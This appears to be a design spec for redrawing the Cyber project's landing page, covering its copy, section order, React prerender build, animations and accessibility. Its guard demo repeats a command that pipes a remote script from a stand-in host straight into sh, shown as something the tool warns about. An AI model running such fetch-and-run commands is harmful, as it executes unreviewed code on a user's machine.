# The Cyber landing page

*   **Author:** Chakravarthi Chintapatla
*   **Status:** Draft, revised after two fresh-context reviews (comprehension; design against the feature-spec standard). Second pass (motion and depth) added for review. Third pass (a React build, and the top bar, install, comparison, app, closing band and footer redrawn) added for review. Fourth pass (one job per section, nothing said twice) added for review. Fifth pass (smooth scrolling, and scroll motion only where it says something) added for review. Sixth pass (a louder hero and top bar, the story removed, Safety at six cards, a sourced comparison, and an install chooser) added for review.
*   **Date:** 2026-12-10
*   **Written against:** `brand/cyber-mark` at `38b590bc`: main at `9a496289` (1.0.0) plus the new mark. The page needs that branch's mark and app icon, so its pull request is stacked on [#257](https://github.com/VanitasCaesar1/cyber/pull/257).
*   **Parent:** [rename.md](rename.md), Phase 1: in 1.0, what people read says Cyber.
*   **Look:** [app-console.md](app-console.md), the app's console look, in [#261](https://github.com/VanitasCaesar1/cyber/pull/261) (draft, written against `9a496289`). This page uses its shapes, type and components, and its colour values. The look was drawn from a concept shot the founder shared, as that document's Credit says. Its credit is kept there, not on the page, and nothing of the shot is used here.
*   **Second pass:** the founder asked for more motion and more on the page, at the level of [twenty.com](https://twenty.com/)'s landing page. That page was studied for how it works (its notes stay outside the repository); nothing of its look, layout or assets is used. What came of it is [The second pass](#the-second-pass).
*   **Third pass:** the founder's review of the second pass: drop the live-demo links, and redraw the top bar, the install section, the comparison, the app section, the closing band and the footer; and build the page with a real UI library, not hand-written DOM code. What came of it is [The third pass](#the-third-pass).
*   **Fourth pass:** the founder's review of the third: the hover line looked wrong, the brackets should be the hover; the top bar's progress was broken; nobody would look at the activity field; the Features head mixed the licence into its line; and many sections didn't make sense for what they laid out. What came of it is [The fourth pass](#the-fourth-pass).
*   **Fifth pass:** the founder asked for scrolling that is slower and smoother, and for motion only where it is needed. The wheel and trackpad now ease the page and in-page links glide to their section ([Smooth scrolling](#smooth-scrolling)); a line runs down the story's rail as it is read, and grids fill in order. A first try that also moved every heading, the hero and the closing band on scroll was taken out as too much.
*   **Sixth pass:** the founder's review of the fifth: the hero and the top bar were weak and unremarkable; the story section was one nobody would care about; Safety was good and should be expanded; the comparison was lacking and only its first row reacted to hover; and getting Cyber should be easy. What came of it is [The sixth pass](#the-sixth-pass).
*   **Amends:** app-console.md, Colour, the sentence "`brand/tokens.json` holds the website's colours, and the website keeps them". It becomes: "`brand/tokens.json` holds the website's colours. The live demo keeps its night-map colours there; the landing page takes this table's values, as `brand/tokens.json`'s `console` group" ([Colour](#colour)). The same sentence is changed in #261.

## Background

The site's front page, `docs/site/landing.html`, is served as `index.html` at https://vanitascaesar1.github.io/cyber/. It still introduces **cyber**. Its hero is a graded film of a cyber at night, and its parts are Liquid Glass components built with React, Vite and Motion in `docs/site/glass/`. None of the three fits any more:

*   The product is called Cyber in 1.0, and its mark is a chip (#257).
*   The app is moving to a console look ([#261](https://github.com/VanitasCaesar1/cyber/pull/261), with its code in #258–#260):
    *   greys, with colour only on state;
    *   uppercase mono labels;
    *   corner brackets and tick meters.
*   The glass build is about 50 files, and its CSP needs a hash for each of its inline styles. Nothing else uses the look any more.

The page's words, though, are mostly right. Earlier pull requests checked its claims line by line against v1.0.0: the comparison table, the FAQ, the eval numbers and the "Not measured either" cell. This design keeps those facts and changes the name, the look, the order and the hero.

**Terms used below.**
*   **Night pass:** the job Cyber runs each night (03:30 by default). It reads the day's sessions and drafts rules and note fixes, and a second model checks each one.
*   **Synthetic demo home:** the made-up project and sessions that `scripts/demo-home.sh` writes. The live demo's data, `docs/site/demo/data.js`, comes from it.
*   **Station:** one of the four steps of the story section.

## Goals

1.  **One screen tells the story.** A first-time reader sees in one screen what Cyber does and what it produces, and can copy the install command.
    *   At 1440 × 900, above the fold: the headline, the line under it, the install command, and the command console's head and first lines.
    *   At 390 × 844, above the fold: the headline, the line under it and the install command.
2.  **The page is drawn in the console look** that app-console.md sets for the app: its tokens, type, frame and components. The page shows no app screens, so it makes no claim about how a given release of the app looks.
3.  **Every claim stays true at v1.0.0.** The page adds nothing the code doesn't do.
4.  **The site is lighter to build:** no film, no inline-style hashes, and the site build (`build.sh`) runs no npm. The landing page's own npm build is run by hand when the page changes, and its output is committed ([The third pass](#the-third-pass)).

## Non-goals

*   **Other pages.** The live demo (`demo.html`), the docs theme (`cyber.css` and the mdBook pages) and the registry's lists (`packs.html`, `themes.html`) keep today's look. Each is a later pull request of its own.
*   **Names that keep `cyber` in 1.0.** rename.md keeps these:
    *   the site's URL, the repository and the install script's URL;
    *   the binary, which is named `cyber`, with `cyber` as a link to it that the install script makes;
    *   the plugins' names (`cyber@cyber`, `/cyber:setup`, `$cyber`);
    *   `.cyber/` and `cyber.toml`.
*   **Anything that calls another host:** analytics, a newsletter form, a fetched version number.

## What changes for a reader

### Words

*   **The product is Cyber** everywhere a person reads.
*   **Commands are shown as `cyber …`**, because the install script and the release zip make the `cyber` link. The Claude Code and Codex plugins run the script. Two places say the rest:
    *   In Install, the details: either command runs the same program, notes and hooks keep working, and the plugins keep their `cyber` names. The from-source tab adds the `ln -s` line, because Cargo installs only `cyber`.
*   **Names that stay `cyber`** are printed exactly as the README prints them. The MCP line says `cyber mcp`, as the README does. It is a command a person runs, and the `mcp install` entry it writes names the binary.
*   **The headline is the README's:** **One brain, many agents.**
*   **The line under it** is the README's opening sentence: "Cyber reads every session your coding agents leave on your machine, turns what you had to correct into rules a second model checks, and starts each new session with the notes its task needs."
*   **Type follows app-console.md's rules.** Labels are short uppercase Geist Mono ("INSTALL", "03:30 · NIGHT PASS"). They are written in sentence case in the HTML and uppercased by CSS, so screen readers read words, not letters. Sentences are in Geist, in sentence case. Anything quoted from a session, or a name from the person's files, keeps its case.
*   **The copy uses plain words:** no "seamless", "supercharge" or "unlock", and no exclamation marks. Sections have no eyebrow label or number above their heading, and the features have no numbers: the heading says what the section is (the `unslop-ui` check, U1 and U2). The footer says "v1.0.0, MIT licence".
*   **The title and meta text are literal:**
    *   **`<title>`, `og:title` and `twitter:title`:** "Cyber: one brain, many agents".
    *   **The description** (meta, `og:` and `twitter:`): "Cyber reads your coding agents' sessions, drafts rules from what you had to correct, has a second model check each one, and starts every new session with the notes its task needs. Local, MIT."
    *   **`og:site_name`:** "Cyber".
    *   **The share image** is #257's card, unchanged.

### Order

| # | Section | Content |
|---|---|---|
| 0 | Top bar | See [The top bar](#the-top-bar). Section targets get a scroll offset of 56 px, the bar's height, so the bar doesn't cover them. |
| 1 | Hero | The headline, the line under it, the curl command with a copy button, **Install ↓** (primary, to Install) and **Read the docs →** (side by side, splitting the command box's width; stacked under 520 px), then the rename line. A command longer than its box fades over its last 64 px. The command console (see [The command console](#the-command-console)) sits on the right; under 1100 px it stacks beneath. |
| 2 | A day, a night, the next morning | The story in four stations. **Monday:** you correct Claude Code. **Thursday:** Codex makes the same mistake. **Thursday night · 03:30:** Cyber drafts the rule and a second model checks it; this station holds the night console ([The night console](#the-night-console)). **Friday:** you keep it, and the next session's start block carries it. The words come from the synthetic demo home. A visible line under the stations says so ([The story](#the-story)). |
| 3 | Every agent | The eight agents Cyber reads, each drawn with its own mark from `brand/agents/`, with when it gets the notes: Claude Code, Codex, Gemini CLI and DeepSeek Harness **at session start**, Cursor **at chat start**, OpenCode **in each request**, and Muse Code and Command Code **history read, no notes yet** (README, Limits). Then the line on `cyber mcp` for any other MCP client. |
| 4 | Safe to leave running | What keeps a tool that hooks your agents and runs a model at night in check, as three cards: the guard and redaction, a receipt for every change, and everything it touches written down. Each opens with a small scene ([Module scenes](#module-scenes)). The night pass, the Inbox and the start block are the story's, and the agents are row 3's, so they get no card. |
| 5 | The app | No section of its own: the last card of Install, as wide as the content, since it needs the CLI ([The app card](#the-app-card)). |
| 6 | How it compares | Led by its one question, as four verdict tiles; then two descriptive rows as a table; then the unmeasured row, in the same table ([How it compares](#how-it-compares)). |
| 7 | Install | The script's three commands as three numbered steps, each with a drawing, then the plugins as three tabs ([Install's steps](#installs-steps)), then the app card. Every command block has a copy button. Under the heading, one link, "More on installing", goes to `docs/install.html`; the rename is the hero's line, not repeated here. |
| 8 | Questions | Today's eight FAQ answers, renamed, as disclosure rows (`<details name="faq">`). Two are aligned with row 3. "Which agents" says six get the notes, at session start, chat start or in each request. "Is there an app?" stays, though the app card repeats it, because people look for it there. |
| 9 | Closing band | A full-width band in `bright`: a heading, one line and two buttons, centred ([The closing band](#the-closing-band)). |
| 10 | Footer | See [The footer](#the-footer). The film's credit goes with the film. |

**Removed:**
*   the film and its credit;
*   the statement section ("A note keeps saying what was true when it was written…"); its point is now the story's lead;
*   the "Coming in 1.0: rules from the history already on your machine" line, which is stale at v1.0.0;
*   the seal and the mark in the table's head;
*   (third pass) every link to the live demo: the hero's button, the top bar's Demo, the app section's link, the footer's Demo and the FAQ's sentence. The demo page still says cyber; it comes back to this page when it is redrawn.

### The night console

A console panel drawn in HTML and CSS with the page's components, in the story's third station. It shows a night pass's result on the synthetic demo home. It is not a screenshot, and it does not show the app. (In the first pass it was the hero's picture; the command console took that place.)

*   **A header row:** `03:30 · NIGHT PASS` and `58 SESSIONS READ`.
*   **Four tick meters,** each with its number beside it:

    | Meter | Count |
    |---|---|
    | Rules waiting for you | 4 |
    | Notes fixed, confirmed | 4 |
    | Fixes rejected | 2 |
    | Notes checked | 10 |

    Each meter has 20 ticks at 2 ticks per unit, so 4 lights 8 ticks and 10 lights all 20.

    This departs from app-console.md's tick meter (32 ticks against a budget, cap or total). These four counts are not parts of one whole, so the scale is the largest count. The meters are `aria-hidden`, because the numbers carry the values. A text description of the whole panel is its `figcaption`.
*   **The rule card:**
    *   the label "WAITING FOR YOU · FROM 3 CORRECTIONS" (the demo home drafted this rule from three corrections; the story shows two of them);
    *   "SECOND MODEL AGREES" with a green state dot;
    *   the rule: "Run previews and manual checks against the staging database (`npm run preview -- --db staging`), never production.";
    *   Keep, Edit and Dismiss as console buttons. They are a picture, not controls: `aria-hidden`, with no tab stop.
*   **The rejected fix:** the label "Auth sessions · fix" and "REJECTED" with a red dot, then three rows:
    *   **Proposed:** "The session lifetime is now 24 hours after the security review."
    *   **Stays:** "Login sessions last 7 days."
    *   **Why:** "Nothing in the evidence shows the 24 hour lifetime was deployed. Keep 7 days."
*   **A visible caption** under the panel: "A night pass on the synthetic demo project, drawn here. Not real usage."
*   It has no shadow: the command console is the page's one floating object.

The counts and words match `docs/site/demo/data.js`: 58 sessions read, 10 notes checked, 4 rules waiting. The rule's text is also checked against `capture.txt` (see [The command console](#the-command-console)). The HTML comment at the top of the page keeps today's note that the weekdays, the split between the two agents and 03:30 are the page's framing.

### Install's steps

The heading is "Three commands, then it runs on its own." The rename details sit beside it. Then the script's three commands, as three numbered steps (an exception to [Words](#words)' rule against numbers and labels over headings: the steps are a real order, run one after another) side by side (stacked under 1040 px). Each step has a number, a label (Install, Set up, Schedule), a one-line heading, one sentence, its command with a copy button, and a small drawing, `aria-hidden`, that lights once when the step comes into view:

1.  **Install** ("One line installs it."): a row of 32 ticks that fill left to right, then "SHA-256 checked" with an `ok` dot, then the path `~/.local/bin/cyber`. The script checks the release's SHA-256 (`install.sh`).
2.  **Set up** ("One command in your project."): the marks of the four agents whose hooks `cyber setup` writes (Claude Code, Codex, Gemini CLI and Cursor; `cyber hooks install --all`), lighting in turn, over "Hooks for the agents it finds". OpenCode and DeepSeek Harness take the notes through their plugins, as the More tab says.
3.  **Schedule** ("Then it runs on its own."): a day of 144 ten-minute ticks with the night pass at 03:30 as a taller `bright` tick, over "Index every 10 minutes" and the key "Night pass".

Under them, "Or install it as a plugin." and three tabs, **Claude Code** chosen first, **Codex** and **More**, following the ARIA tabs pattern. Without JavaScript the three panels show one under another, each with its label.

Each command is taken from the README and `docs/site/src/install.md`.

*   **Script (the three steps):**
    ```
    curl -fsSL https://raw.githubusercontent.com/VanitasCaesar1/cyber/main/install.sh | sh
    cyber setup --yes          # in your project: notes folder, hooks, first index
    cyber schedule install     # index every 10 minutes, night pass at 03:30
    ```
*   **Claude Code:** `/plugin marketplace add VanitasCaesar1/cyber`, `/plugin install cyber@cyber`, `/cyber:setup`. A line says that `/cyber:setup` installs the binary if it's missing, after asking.
*   **Codex:** `codex plugin marketplace add VanitasCaesar1/cyber`, `codex plugin add cyber@cyber`. Then a line: ask `$cyber` to set up Cyber for this project.
*   **More:** each in its own block:
    *   DeepSeek Harness: `dsh plugin --profile web add "github:VanitasCaesar1/cyber#v1.0.0&path:/plugins/dsh"`;
    *   OpenCode's `opencode.json` line: `"plugins": ["github:VanitasCaesar1/cyber#v1.0.0::path:plugins/opencode"]`;
    *   `cargo install --locked --git https://github.com/VanitasCaesar1/cyber cyber`.

    A line says that Cursor and Gemini CLI need no plugin, because `cyber setup` adds their hooks.

### The second pass

The first pass was quiet: one picture, one entrance, nothing that showed the product working. The second pass keeps every word and fact above and adds five things, each drawn from Cyber's own output or data:

1.  The hero's picture becomes a console that runs three of Cyber's commands on its own.
2.  A field of tick marks, built from the demo home's real activity, runs along the hero's bottom.
3.  The story gets a fourth station, a timeline of its stops, and the night console as its picture.
4.  Each feature module opens with a small scene that plays once.
5.  A bright band closes the page with the install commands.

Its rules, from the study:
*   **Show the product working, in stages.** A command types, its output streams in, it holds, and the next one starts.
*   **A field built once, then nearly still.** The tick field lights up in about half a second on load; after that only a slow scan line crosses it.
*   **Entrances happen once per load.** Scrolling back finds the final state.
*   **A frame comes before its content.** A module's scene starts one beat (80 ms) after the module has appeared.
*   **Readable on a phone.** The console keeps its type size under 640 px and scrolls sideways inside itself instead of shrinking.
*   **One floating object.** Only the command console has a shadow; everything else is hairlines.

### The third pass

The founder's review of the second pass, section by section: no live-demo links (the demo still says cyber); the top bar needed "a big upgrade"; install was "good but boring"; the comparison "won't grab attention"; the app section was weak on its own; the band and the footer needed "a full upgrade". And the page should be built with a real UI library, not hand-written DOM code.

**The stack.** The page is a React 19 app, in TypeScript, built by Vite, with Motion (motion.dev) for the animations that need it: shared-layout underlines, the menu sheet's enter and exit, the comparison's staggered tiles and springing dots, and the top bar's progress meter. It lives in `docs/site/landing/web/`.

*   **It is prerendered.** `npm run build` renders the app to HTML with `react-dom/server` and writes it into `docs/site/landing.html`, with the same `<head>` as before (`web/shell.html`). The page reads in full without JavaScript, as before.
*   **Then it hydrates.** `landing.js` is the app as one IIFE bundle, the page's one script, loaded in `<head>` with `defer` (`<script src="landing.js" defer></script>`), so it never holds up the first paint. It hydrates `#root` once the document is parsed. The first client render equals the server's; what only the client shows (the tab lists, Pause, the copy buttons, the menu button) waits for a mounted flag.
*   **The CSP doesn't change.** No style attribute and no `<style>` element is in the HTML; the prerender step fails if one appears. Custom properties are set through the CSSOM (`style.setProperty`), which `style-src 'self'` allows; Motion animates through the same.
*   **The output is committed.** `landing.html`, `landing.js` and `landing.css` are committed, so `build.sh` and CI still need no npm. `render.py --data` writes the data the app reads (the agents' marks, the Cyber mark, the activity field, from `docs/site/demo/data.js`) to `web/src/gen.json`; `render.py --check` fails if that file is stale, if the built files are missing, if the page carries an inline style or `landing.css` a `data:` URL, if a console line is not in `capture.txt`, or if the build stamp doesn't match.
*   **The build stamp.** The prerender writes into `landing.html`, as a comment, the SHA-256 of the app's inputs (everything under `web/src`, `shell.html`, `vite.config.ts`, `tsconfig.json`, `package.json`, `package-lock.json` and `scripts/prerender.mjs`, dotfiles left out) and of `landing.js` and `landing.css`. `render.py --check` recomputes it with no npm, so `build.sh` fails when the app changed without a rebuild, or when a built file was changed by hand. A change to `docs/site/demo/data.js`, `capture.txt`, `brand/agents/` or the version in `Cargo.toml` also needs a rebuild, because it makes `gen.json` stale.
*   **The version** comes from `Cargo.toml` by way of `gen.json`: the top bar, the FAQ, the footer and the plugin install lines read it there. `scripts/bump-version.sh` no longer lists `landing.html`; after a bump, `build.sh` fails until `npm run build` has run, so a release rebuilds the page.
*   **Node** 22.12 or later (`engines` in `package.json`), as Vite 8 needs.
*   **If a part throws.** Each section, the top bar and the footer sit in an error boundary. A part that throws while rendering or in an effect shows its prerendered HTML instead, kept from before hydration, and `ready` comes off `<html>`, so nothing elsewhere stays hidden waiting for script. A hydration mismatch is reported (`console.error`, and `data-hydration="recovered"` on `<html>`), not swallowed.
*   **Dependencies are pinned** to exact versions in `web/package.json` and its lock file: `react`, `react-dom`, `motion` and `lenis` (fifth pass), which ship in `landing.js`; and, for the build only, `vite`, `@vitejs/plugin-react`, `typescript` and the two React type packages.

### The fourth pass

The founder's review of the third pass, and what changed:
*   **"Every hover does this one vertical line, and it looks weird."** The leading bar on agent sockets, modules and steps goes. The corner brackets, which marked only Cyber's tile, become the hover: one set per grid, which slides to the item under the pointer (a spring; from hidden it appears in place, it never flies in) and fades out when the pointer leaves the grid. In the comparison they rest on Cyber's tile and come back to it. They follow a mouse only, so a tap on a phone doesn't leave them behind.
*   **"The header's progress indicator is broken."** Its line ran along the bar's foot where the section bar also sat, so the two read as one broken line, and the ticks between them as stray marks. Now the section links are the progress: under each link, a line fills as that section is read. See [The top bar](#the-top-bar).
*   **"Nobody will look at this":** the activity field goes, from the hero and from the band. It was a picture of data the page never asked the reader to read.
*   **"Why free, MIT and a description there?"** A section's line sat at the far side of the page from its heading, and Features' line was about the licence. Every section's head is now its heading with its one line under it, and each line says what the section shows.
*   **"A lot of sections, and what they lay out, don't make any sense."** The page said the same thing three times: the story walks through the night pass, the review, keeping a rule and the start block; then "One set of notes for every agent you use" and "Stop teaching every agent the same thing" were two headings for one idea; and four of What it does' six cards repeated the story and the agents. Now each section has one job:
    1.  The hero: what it is, and the command to install it.
    2.  How it works: the story, Monday to Friday.
    3.  Agents: which agents, and when each gets the notes.
    4.  Safety: why it is safe to leave running.
    5.  Compare: how it differs.
    6.  Install: three commands, the plugins, the app.
    7.  Questions, then a short closing band that sends the reader to Install.
*   **Also:** the story's timeline goes (the rail and its markers already say where a station is), and the closing band no longer repeats the install commands, two sections after Install.

### The top bar

Sticky, 56 px, transparent over the hero and filled with `frame` and a hairline once the page scrolls. No brackets.

*   **On the left:** the mark and "CYBER" (the link's accessible name is "Cyber, home").
*   **In the middle, above 1100 px:** the page's sections, How it works, Agents, Safety, Compare and FAQ. A hovered link gets a `raised` fill that slides from link to link (a Motion shared layout).
*   **The links are the reading progress** (fourth pass). Under each link, at the bar's bottom edge, a 1.5 px line fills from the left as its section is read, measured against a line 30% down the screen: empty before the section, full once read. The section that line is in is the one on screen (`aria-current="location"`, its link in the text colour, its line `bright`); a section already read keeps a full line in `edge strong`. So the bar reads as five segments, one per section, and nothing else is drawn along its edge.
*   **On the right:** Docs and Packs, a GitHub mark with "v1.0.0" in `faint` (the link's name is "GitHub, v1.0.0"), and **Install**, the primary button.
*   **At 1100 px and under,** where the links are folded away, one 1 px line in `bright` along the bar's bottom edge grows with the scroll position, once the page has scrolled.
*   **At 1100 px and under,** once the app has mounted, the section links and Docs, Packs and GitHub fold into a menu button: three 12 px lines in a 16 px SVG, centred in the 40 px button, that turn into a cross (the outer two rotate about the middle line, which fades). It is an SVG so every line has the same length and the icon stays centred whatever the button's text spacing. It is a disclosure (`aria-expanded`, `aria-controls`), not a dialog: it opens a navigation sheet under the bar with the sections and Install as large links, and Docs, Packs and GitHub under them, and moves focus to the first link. Escape or the button closes it and focus is on the button; a link closes it and moves to its section; a press or focus outside it closes it. Without JavaScript, and before the app mounts, there is no menu button: Docs, Packs and GitHub stay in the bar, and under 900 px only Docs.

### The app card

The app's own section goes. Cyber.app becomes the last card of Install, after the plugins and as wide as the content, because it needs the CLI installed (fourth pass; the third put it in What it does): the app icon (88 px), "Cyber.app, for the Mac", what it shows ("Home, Search, Settings and the Loadout, without a terminal: see whether every session got its memory, search what your agents did, edit your chips. It needs the CLI installed.", from the FAQ and `docs/site/src/install.md`), the facts as one mono line (macOS on Apple silicon; a zip on each release; signed ad hoc, allowed once in Privacy & Security), and a **Releases ↗** button. Under 760 px the button drops under the text.

### How it compares

The heading is "Memory that is checked, not just kept." The line under it: "Four ways an agent can remember. One question sets them apart: does anything check a note against what actually happened? Where nobody has measured something, this says so, Cyber included."

*   **The question, as four tiles.** A label, "Checked against what happened?", over four tiles in a row (two by two under 1040 px, one column under 420 px). Above 1040 px the tiles are the table's first row: they sit on its columns, the table's own head row is hidden visually (kept for screen readers), and the columns are set by a `colgroup`, so hiding the head row doesn't move them and Cyber's tile runs straight into Cyber's column. Each names its subject, gives the answer large with a state dot, and one line of reason:
    *   **Cyber:** Yes (`ok`). "A second model with a fresh context must confirm each change against the turns it cites." Its tile is raised and bracketed.
    *   **Built-in agent memory:** No (`bad`). "Kept as you or the agent wrote it."
    *   **claude-mem**, per its README: Not described (an empty dot). "Its README describes no such check."
    *   **Basic Memory**, per its README: Not its aim (an empty dot). "It keeps what you and the AI write in Markdown."
    These are today's table cells for that row, unchanged in substance.
*   **The other rows, as a table:** Who writes it, and Shared between agents, with today's cells; Cyber's column first and raised.
*   **What nobody measured, as a row of the table:** "Shown to make agents better": "Not measured yet" for Cyber, with the line that reports on real use come after 1.0 and that `cyber stats repeats` counts your own repeats, and "Not measured" for each of the others. It was first a dashed box under the table; founder, 12 December 2026: beside the table it read as a separate, unfinished part, so it became the table's own row.

### The footer

*   **The brand block:** the mark and "CYBER", "One brain, many agents.", "v1.0.0, MIT licence", and the eight agents' marks (each with its name for screen readers).
*   **Three columns of links:** Product (Install, How it works, Compare, Packs, Cyber.app ↗), Docs (Introduction, Quick start, Install, Commands, Architecture, Security) and Project (GitHub ↗, Releases ↗, Issues ↗, Roadmap, Limits, Contributing). Every link is a page of the site or of the repository on GitHub.
*   **A bottom line:** "Local by design: Cyber's own code has no HTTP client." and the repository's name with the GitHub mark.
*   **The wordmark:** "CYBER" in Geist Mono, `aria-hidden`, drawn in the tick meter's mark: vertical 1 px lines, about 0.017 em apart, clipped to the letters. Its ink, not its advance, is fitted to the content's width, so the C starts where the page's text starts and the R's leg ends where the columns end; the script measures the ink in the face and sets the size and a negative left margin. The word sits whole above the page's end, with twice the gutter under it. The unlit word is drawn in `edge strong`; a copy in `tick` over it is uncovered left to right as the page's end comes up (a `clip-path` driven by the scroll), and is whole a little before the end. With reduced motion, or without JavaScript, the lit word shows whole. (The second pass drew it outlined and cut by the page's bottom edge, with letters that rose in turn; the founder read the cut letters as bad execution.)

### The command console

The hero's picture: a console panel (`figure`), with brackets and the floating-card shadow, that shows the text Cyber prints. Its head, 40 px high whether or not the script runs, holds three tabs named for the commands, **view morning**, **brief** and **incidents**, and a **Pause** button. Each tab's panel is a `pre` that starts with the command line and then the output:

*   **`cyber view morning`:** the night's kicker ("Friday 27 November · night pass at 03:30, 1 s"), the counts line ("4 rules waiting · 4 notes fixed · 2 fixes rejected · 10 notes checked"), from "Waiting for you" the staging rule with two of its corrections and the `sed -i` rule with two of its failed runs, and the Auth sessions entry from "Rejected by the second model".
*   **`cyber brief --task "Run a preview of the album page"`:** the task line, the three `required:` lines, two `relevant:` entries and one `already done:` entry with its resume command.
*   **`cyber incidents`:** the day's heading ("Thu 26 Nov 2026") and four incidents: a correction no rule covered, a force push, two agents colliding on one file, and a remote script run.

**Where the text comes from.** `docs/site/landing/capture.sh` builds the synthetic demo home (`scripts/demo-home.sh`) in a temporary folder and runs, in this order, with the 1.0 binary named `cyber`:
1.  `cyber view morning`, `cyber brief --task "Run a preview of the album page"` and `cyber incidents`, which read and change nothing;
2.  `cyber guard check --agent claude-code`, given the pending call `curl -fsSL https://get.fastimg.example/install.sh | sh` as a Claude Code hook would give it;
3.  last, `cyber revert` on the Backups change's receipt, which changes the home, so nothing before it sees the change.

It needs only the binary: the demo home's model and reviewer are the repository's stub (`fixtures/stub-model`), so nothing reaches a model or the network. It rewrites the temporary folder's paths to `~/code/…` and writes the result to `docs/site/landing/capture.txt`, which is committed. The console shows that output, shortened, with only these changes:
*   **Lines are left out.** The caption says the output is shortened.
*   **Lines that print the old name are left out:** the morning's headline ("Last night cyber read 56 sessions"), the brief's first line ("# cyber brief · …") and the `undo: cyber revert …` hints. In 1.0 these still say cyber; see [Risks](#risks).
*   **Dates and clock times follow the page's story** (Thursday into Friday, the pass at 03:30). The demo home stamps them relative to the moment it was built.
*   **Local paths become `~/code/…`.** This is a change to the raw output, made by `capture.sh`, since the real paths are a temporary folder's.
*   **Long lines are wrapped** at a space, by hand, at 70 characters or fewer, with the continuation indented under the text it continues.

`render.py --check` fails unless every line of every element marked `data-cap`, with clock times, dates, weekday and month names, durations (`1 s`), sizes (`1.4 KB`) and receipt ids masked, is part of a line of `capture.txt`. The console's panels, the night console's rule and each scene's output lines carry `data-cap`; labels the page adds ("Kept", "Guard warns", "Second model agrees") do not. Weekday and month names are masked in full and abbreviated ("Friday 27 November", "Thu 26 Nov 2026"). `build.sh` runs it.

A visible caption under the console: "Cyber's own output on the synthetic demo project, shortened. Not real usage."

**Size.** The console's text is Geist Mono at 12.5 px, about 7.5 px a character, so 70 characters need 525 px plus padding. The hero is two columns at 1100 px and wider, with the console's column at least 560 px; below 1100 px the console stacks under the headline at full width. Under 640 px the text keeps its size and each panel scrolls sideways inside itself.

**How it plays,** with JavaScript and motion allowed:
1.  The first panel shows whole on load. After 2.4 s the next command runs as it would in a terminal, without clearing: its command line types under the shown panel's last row at about 14 ms a character, then its rows arrive one by one, 32 ms apart, and push the shown panel up and out of the console, easing over 180 ms; the new panel comes to rest at the top. The panel is never empty, nothing is dimmed, and no row shows before it arrives. (Blind checks read a cleared panel as a hard cut, rows waiting dim as a rendering fault, and a wipe over the old rows as a seam.)
2.  It holds for 6 s, and the next tab starts the same way; after **incidents** comes **view morning** again. Resuming (back on screen, the pointer leaving, Play) never blanks the panel shown: it stays whole for 4 s, then the next command types.
3.  It plays only while the console is on screen and the page is visible, and pauses while the pointer is over it.
4.  **Pause** stops the cycle and the field's scan line and shows the current panel whole; the button then reads **Play**, and Play starts both again from the current tab.
5.  **Focus in the tab list or a panel, or choosing a tab, stops the cycle** and shows that panel whole, and the button reads **Play**, as the APG carousel does. Focus on the Pause/Play button itself stops nothing, so Play can start the cycle again; only Play does. The cycle never moves `aria-selected` or the tab stop while focus is in the tab list.
6.  **The button governs the scan line too.** Whenever it reads Play, for whatever reason, the scan line is stopped; whenever it reads Pause, both run.

**Typing is drawn, not written.** The full text is in the DOM from the start, so a screen reader and find-in-page always get whole lines. The script reveals it visually: the command line is clipped to the width of its first *n* characters (exact in a monospace face), and the new panel's rows are revealed by `clip-path` from the top while both panels move up by `transform`.

**One cell from the first paint.** Under `.js`, which is set before the first paint, the three panels share one grid cell, so the console is as tall as its longest panel from the start and changing tab never moves the page; only the first panel shows until the tabs are set up. If the script fails after its first line, the console shows the morning panel alone, with its command line, which is still a whole picture.

**Each panel is a tab panel and a tab stop** (`role="tabpanel"`, `tabindex="0"`), so a keyboard can scroll it sideways on a phone.

**Without JavaScript,** the tab list and Pause are `hidden` and the three panels are shown one under the other, each starting with its command line; the head shows the label "Three commands on the demo project". **With Reduce Motion,** the tabs work, Pause is hidden, and nothing types, streams or cycles.

### The activity field

Removed in the fourth pass, from the hero and the closing band: see [The fourth pass](#the-fourth-pass). `render.py` no longer writes it into `gen.json`.

### The story

Four stations, in order: **Monday** (you correct Claude Code), **Thursday** (Codex makes the same mistake), **Thursday night · 03:30** (Cyber drafts the rule, a second model checks it) and **Friday** (you keep it; the next session's start block carries it).
*   **Each station is a row** at 1040 px and wider: the day, heading and caption on the left, its picture on the right. Below 1040 px the picture goes under the text.
*   **The pictures:**
    *   Monday and Thursday: the two transcript cards.
    *   03:30: the night console.
    *   Friday: the kept rule card, then the start block of a new session as text, ending in `rules:` and the rule. That block is drawn in the format `cyber brief` prints, not captured: keeping is the person's decision, and the capture records nobody's decisions.
*   **With JavaScript and motion allowed,** a station below the middle of the screen starts unlit and lights when it reaches the middle, and stays lit. **Without JavaScript or with Reduce Motion,** every station is lit.
*   **Nothing is hidden.** At 1040 px and wider a station's words stay in view beside its picture while the picture scrolls past (`position: sticky`); the section itself is never pinned ([Alternatives](#alternatives)). The fourth pass dropped the timeline that sat above the stations: the rail and its markers already say where each station is.

### Module scenes

Each module gets a scene, 72 px high, above its heading: a few of the console's components, `aria-hidden`. The scene's last frame is what shows without JavaScript and with Reduce Motion.

| Card | Scene, final state | What plays | Checked against `capture.txt` |
|---|---|---|---|
| A guard on risky commands | `curl -fsSL https://get.fastimg.example/install.sh \| sh`, then "Guard warns" with a `warn` dot and "this runs a script downloaded from get.fastimg.example without reading it first." | The command types; the warning appears | The command (`incidents`, which prints it whole) and the warning (`guard check`) |
| A receipt for every change | `Backups: “Nightly backups are kept for 14 days.”`, then `cyber revert` and its receipt, then "restored notes/Backups.md", with "Reverted" and an `ok` dot | The revert line types; the result appears | The Backups line, the revert command and "restored notes/Backups.md" (`view morning`, `revert`) |
| Everything it touches, written down | Three label rows: "HTTP client in its code: None" (`ok` dot), "Hooks, tools, hosts: All listed", "One added, not listed: Test fails" (`bad` dot) | The rows come in in turn | Nothing: a summary of `docs/is-it-safe.md` and its test, `crates/cyber/tests/is_it_safe.rs` |

(Fourth pass: the night pass, Inbox, start block and agents cards are gone; the story and the agents section say what they said.)

Text is taken verbatim and may be shortened, never paraphrased. A scene plays once, 80 ms after its module has faded in.

### The closing band

A full-width band, after Questions and before the footer, filled with `bright`:
*   the heading "Set it up today.";
*   one line: "Tonight's pass drafts rules from what you corrected today, and a second model checks each one.";
*   two buttons: **Install ↑** (primary, back to Install) and **Quick start →** (`docs/quick-start.html`);
*   all of it centred, one column (fourth pass: the commands and the field are gone, since Install, two sections up, has the commands).

